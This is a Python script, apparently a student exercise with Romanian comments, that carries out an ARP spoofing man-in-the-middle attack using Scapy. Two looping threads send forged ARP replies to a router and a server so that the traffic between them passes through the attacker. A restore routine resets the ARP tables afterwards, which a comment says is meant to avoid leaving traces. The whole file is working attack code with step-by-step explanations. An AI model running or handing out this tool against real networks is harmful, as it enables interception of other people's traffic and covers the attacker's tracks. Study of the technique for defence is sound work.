'''
    Sources:
    https://www.geeksforgeeks.org/python/python-how-to-create-an-arp-spoofer-using-scapy/
    https://www.imperva.com/learn/application-security/arp-spoofing/
'''

import sys
import threading
import time
import scapy.all as scapy
from colorama import Fore

'''
    Cum functioneaza?
    In primul rand, ca atacator, trebuie sa am acces la retea (aici, trebuie sa am acces la router si server prin mac).
    Pe scurt, atacatorul trimite pachete ARP false catre router si server, incarcandu-le tabelele ARP cu adresa mac a atacatorului.
    Tabela ARP asociaza adresele IP cu adresele mac, astfel routerul si serverul vor stii care sunt ip-urile fiecaruia, dar vor fi mapate la mac-ul vor fi 
    mapate catre atacator.
    Astfel, cand routerul sau serverul face request catre celalalt, atacatorul va putea vedea traficul dintre acestea (request-urile trecand implicit prin atacator)
'''

def get_mac(ip):
    #fac un request ARP la adresa ip data ca parametru pentru a baga MAC-ul in cache
    request = scapy.ARP(pdst=ip)
    #fac un broadcast pe intreaga retea pentru a gasi adresa MAC cu IP-ul dat ca parametru
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    #combin request-ul ARP cu broadcast-ul
    request_arp = broadcast / request  
    # trimit request-ul ARP si astept raspuns (intreb in broadcast cine are IP-ul dat prin requestul ARP)
    answer = scapy.srp(request_arp, timeout=3, verbose=False)[0]

    #answer returneaza o lista de tupluri de tip (request, response), din care extrag primuul pachet unde la poz 1 gasesc MAC ul
    return answer[0][1].hwsrc


# Forge-uiesc pachete fake ca sa incarc tabela ARP
def spoof(ip_target, ip_source):
    packet = scapy.ARP(op = 2, pdst = ip_target, hwdst = get_mac(ip_target), psrc = ip_source)
    scapy.send(packet, verbose = False)
    print(Fore.YELLOW + f"[+] Spoofing {ip_target} pretending to be {ip_source}")


# De ce fac restore? Dupa ce am facut spoofing, sa nu las urme in spate, server si middle sa nu si dea seama ca ceva nu e in regula
def restore(ip_target, ip_source):  
    # luam adresele MAC reale
    mac_target = get_mac(ip_target) 
    mac_source = get_mac(ip_source)
    # cream pachet cu adresele MAC corecte
    packet = scapy.ARP(op=2, pdst=ip_target, hwdst=mac_target, psrc=ip_source, hwsrc=mac_source)
    # trimitem pachetul de mai multe ori ca sa fim siguri ca tabelul ARP e actualizat
    scapy.send(packet, count=5, verbose=False)
    print(Fore.GREEN + f"[+] Restoring {ip_target} to its original state.")

# Hey router, eu sunt server, promit
def spoof_r():
    while True:
        spoof("198.7.0.1","198.7.0.2")
        time.sleep(5)

# Hey server, eu sunt router, promit
def spoof_s():
    while True:
        spoof("198.7.0.2","198.7.0.1")
        time.sleep(5)

try:
    # Le fac daemon uri ca sa se termine cand se termina threadul principal
    thread_router = threading.Thread(target=spoof_r, daemon=True)
    thread_server = threading.Thread(target=spoof_s, daemon=True)
    
    thread_router.start()
    thread_server.start()

    thread_router.join()
    thread_server.join()
except KeyboardInterrupt:
    print(Fore.RED + "\n[!] Detected CTRL+C, restoring network...")
    restore("198.7.0.1", "198.7.0.2")
    restore("198.7.0.2", "198.7.0.1")
    print(Fore.WHITE)
    sys.exit(0)

